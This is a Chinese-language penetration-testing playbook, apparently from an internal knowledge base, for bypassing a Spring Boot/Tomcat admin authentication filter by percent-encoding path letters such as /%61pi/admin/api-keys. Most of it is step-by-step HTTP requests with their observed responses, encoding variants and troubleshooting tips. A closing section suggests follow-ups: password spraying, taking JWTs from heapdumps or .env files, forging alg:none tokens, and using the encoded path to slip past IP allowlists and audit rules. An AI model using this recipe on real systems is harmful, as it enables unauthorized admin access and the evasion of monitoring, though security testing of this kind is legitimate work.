# Spring Security 管理接口认证过滤器 URL 编码路径绕过

## 一句话原理

Spring 应用里有**两次**路径解释：

1. `FilterChainProxy`（认证过滤器）在 `DispatcherServlet` **之前**运行，用 `request.getRequestURI()` 的**原始未解码**字符串做前缀匹配（`antMatchers("/api/admin/**")` / `PathPatternRequestMatcher` / 自写 filter 的 `startsWith`）。
2. Tomcat 在派发前会把 `%61` 这类百分号编码**解码**，得到 `/api/admin/...`，`RequestMappingHandlerMapping` 照常映射到 `AdminController`。

于是：

```
GET /%61pi/admin/api-keys   →  filter 匹配 "/%61pi/admin/api-keys"，不等于 /api/admin/** → 放行
                            →  Tomcat 解码 → /api/admin/api-keys → AdminController.apiKeys()
```

> 机制为与回显一致的推断（过滤器放行 + 控制器参数校验被执行），非源码核对。

## 适用前提（缺一不可）

- Spring Boot + Spring MVC + Tomcat（WebFlux/网关栈的 `PathPattern` 行为不同）；
- 鉴权是**路径前缀匹配**：`requestMatchers("/api/admin/**").authenticated()`、或自写 `OncePerRequestFilter` 里 `getRequestURI().startsWith("/api/admin")`；
- 前置 nginx / CDN **不**自己做 URI 归一化或直接拦编码路径；
- 明确目标：这条只穿透**认证层**，控制器里的 `@PreAuthorize` / `SecurityContext` 取值 / 业务权限判断仍然生效。

## 先分层：401 到底是谁返回的

先发一条 canonical 请求，看响应体是不是应用自己的信封（如 `{"code":40110,"message":"auth required","data":null}`）。若是统一 JSON 信封，说明 401 由应用过滤器产出，值得继续；若 `Server: CloudFront` / nginx 403 小页，那是边缘层，走别的路子。

## 复现步骤（同一 body / 同一 header，只改路径）

所有请求用 `curl --path-as-is --noproxy '*'`，Windows 下 `curl.exe`。

### 1) 基线：canonical 路径被拦

```http
GET /api/admin/summary HTTP/1.1
Host: <TARGET>
User-Agent: Mozilla/5.0
Accept: application/json
```

```http
POST /api/admin/api-keys HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"name":"pentest-probe"}
```

期望：

```http
HTTP/1.1 401 Unauthorized
{"code":40110,"message":"auth required","data":null}
```

### 2) 正控：首段字母编码

```http
POST /%61pi/admin/api-keys HTTP/1.1
Host: <TARGET>
Content-Type: application/json

{"name":"pentest-probe"}
```

实测回显（绕过成立）：

```http
HTTP/1.1 400 Bad Request
{"code":40001,"message":"validation failed","data":{"name":"must not be blank"}}
```

判读：**同一个 Admin 控制器、同一段参数校验被执行**，而认证过滤器没拦 —— 认证层已被绕过。`400 validation failed` 在这里不是坏事，正是"进了控制器"的证据（该靶的校验器把 `name` 判成 blank，说明 DTO 绑定路径与 canonical 完全一致）。

### 3) 授权层探针

```http
GET /%61pi/admin/settings HTTP/1.1
Host: <TARGET>
X-Console-Request: browser-v2
```

```http
HTTP/1.1 403 Forbidden
{"code":40310,"message":"forbidden","data":null}
```

→ 认证层被绕过，控制器内的权限判断仍在。**这是本条最常见的终点。**

### 4) 空 SecurityContext 的强信号

```http
GET /%61pi/admin/summary HTTP/1.1
Host: <TARGET>
```

```http
HTTP/1.1 500 Internal Server Error
{"code":50000,"message":"internal error","data":null}
```

→ 处理器里 `SecurityContext.getAuthentication().getPrincipal()` 拿到 null 抛 NPE。**500 比 400 更能证明"请求已经执行到控制器方法体内部"**，用它给绕过定性最稳。

### 5) 批量分档

对 `%61pi` 前缀遍历全部已知 `/api/admin/**` 端点（清单位于 KB 940 actuator metrics 的 uri 标签，可直接拿到全量路由），按状态码分档：

| 状态 | 含义 | 价值 |
|---|---|---|
| 200 + data | 完全未授权读取，授权层也缺 | critical |
| 400 validation failed | 进控制器、参数校验先执行 | 认证层已破，可做参数枚举/DTO 探测 |
| 403 forbidden | 进控制器、业务权限拦截 | 认证层已破，需合法管理员身份 |
| 500 internal error | 进控制器、空上下文 NPE | 认证层已破，可枚举哪些 handler 依赖身份 |
| 404/40401 | 路由不存在或依赖业务实体 | 无信息 |
| 401 | 该端点不在被绕过的规则内，或匹配器用了解码路径 | 此路不通 |

## 编码变体清单（按性价比排序）

| 变体 | 说明 |
|---|---|
| `/%61pi/admin/...` | 首段首字母编码，最有效 |
| `/%61pi/%61dmin/...` | 两段都编码，试匹配粒度 |
| `/api/%61dmin/...` | 只编码第二段；判断规则是不是只挂在 `/api/*` 上 |
| `/api/admin/%73ummary` | 末段编码；部分实现只校验前缀时也有效 |
| `/%61pi/admin/../admin/...` | 与归一化组合，本靶未验证，慎用 |
| 大小写 `/API/admin/...` | Tomcat servlet 映射大小写敏感，多半 404，不如 %xx 稳 |

**不要**用 `%2f`、`%5c`、`%00`、`;`、`//`：Tomcat/`StrictHttpFirewall` 会直接 400，那是另一条检测面（见 KB 796 的全阴性清单），混在一起会把归因搞乱。

## 判定成立 / 不成立的边界

成立必须同时满足：

1. canonical 路径**稳定** 401，且响应体是应用自己的信封；
2. 编码路径用**完全相同的 body/header**，返回非 401；
3. 非 401 的响应内容能证明进入了控制器（参数校验报文 / 业务错误码 / NPE 500 / 真实数据），**不是** 404 或网关兜底页；
4. 重复 2~3 次结果一致（排除偶发）。

不成立：

- 编码路径也 401 → 该实现按**解码后路径**匹配（Spring Security 6.x 某些 `UrlPathHelper` 配置、或自定义 filter 自己先 decode），方向错误，转去打凭据/签名；
- 编码路径 400 但 body 是 `Whitelabel Error Page` / 空 body / `Bad Request` 纯文本 → 被 Tomcat 或 `StrictHttpFirewall` 挡在 Servlet 之外，控制器没执行，**不是绕过**；
- 401 变 404 → 只是路由没匹配上。

## 失败时的常见原因

1. **客户端先归一化**：curl 默认会处理 `..`、`//`，某些构建还会解码 `%xx`。必须 `--path-as-is`，并用 `curl -v` 核对 request line 是否原样发出。
2. **前置层解码/规范化**：nginx `merge_slashes on`、CDN 的 URI normalize 会吃掉编码或直接 400。看 `Server:` 头和 400 页归属判断是谁拦的。
3. **StrictHttpFirewall**：默认拒绝 `%2f`/`%5c`/`%00`/分号，但**放行普通字母的 `%xx`**——所以 `%61` 能穿、`%2f` 不能穿，这是两件事，别混判。
4. **Spring Security 版本差异**：6.1+ 的 `PathPatternRequestMatcher` 与 `AntPathRequestMatcher`、以及是否配置 `UrlPathHelper.setUrlDecode(true)`，决定了匹配器看到的是 raw 还是 decoded 路径。**必须在本目标上做 A/B 对照**，不要跨目标套结论（对照 KB 796 的全阴性结论：另一目标上 `%31`、`%73` 编码段被解码后仍命中同一 403 规则）。
5. **代理/TUN 环境影响**：本机有 fake-IP 或全局代理时，`--noproxy '*'`（必要时 `--resolve` 钉真实 IP）是必须的，否则拿到的是本地代理的响应。
6. **误把 WAF 的 400 当绕过**：看响应体结构与 Content-Type。应用信封 vs 网关纯文本，一眼可分。

## 绕过之后的收益判断（重要）

这条绕过击穿的是**认证**，不必然击穿**授权**：

- 若编码路径能拿到 200 数据 → 直接升级为 `unauthorized`（未授权读取），把 finding 改成 high/critical；
- 若只到 400/403/500 → 属**纵深防御被击穿**，单条价值 medium。此时正确的下一步是去搞一个**任意合法管理员身份**：
  - 弱口令 / 口令喷洒（管理后台登录口）
  - heapdump / `.env` / 日志 / 前端 bundle 里泄露的 JWT 或密钥
  - JWT 可离线伪造（alg:none、弱 HS256 密钥）
  - 一旦有了合法 token，**编码路径仍然值得用**——它可以绕开对 `/api/admin` 前缀额外挂的 IP 白名单/频控/审计规则（如果存在）。

## 阴性对照记录（本靶实测，可直接照抄当模板）

以下均在无凭据下测试，全部仍为 401，说明绕过点**唯一**是路径编码，不是头伪造：

```
伪造 X-Console-Request: browser-v2                 → 401
alg:none JWT（sub=admin, role=ADMIN）              → 401
Authorization: Bearer （空 / null）                → 401
Basic 任意凭据                                     → 401
X-Forwarded-For / X-Real-IP / X-Original-URL /
X-Forwarded-Prefix                                 → 401
OPTIONS / POST / PUT / PATCH / DELETE /
X-HTTP-Method-Override                             → 401
canonical /api/admin/** 全端点                      → 401
```

这条对照组很值钱：它证明"不是认证头被忽略"，而是"过滤器压根没看到这个路径"。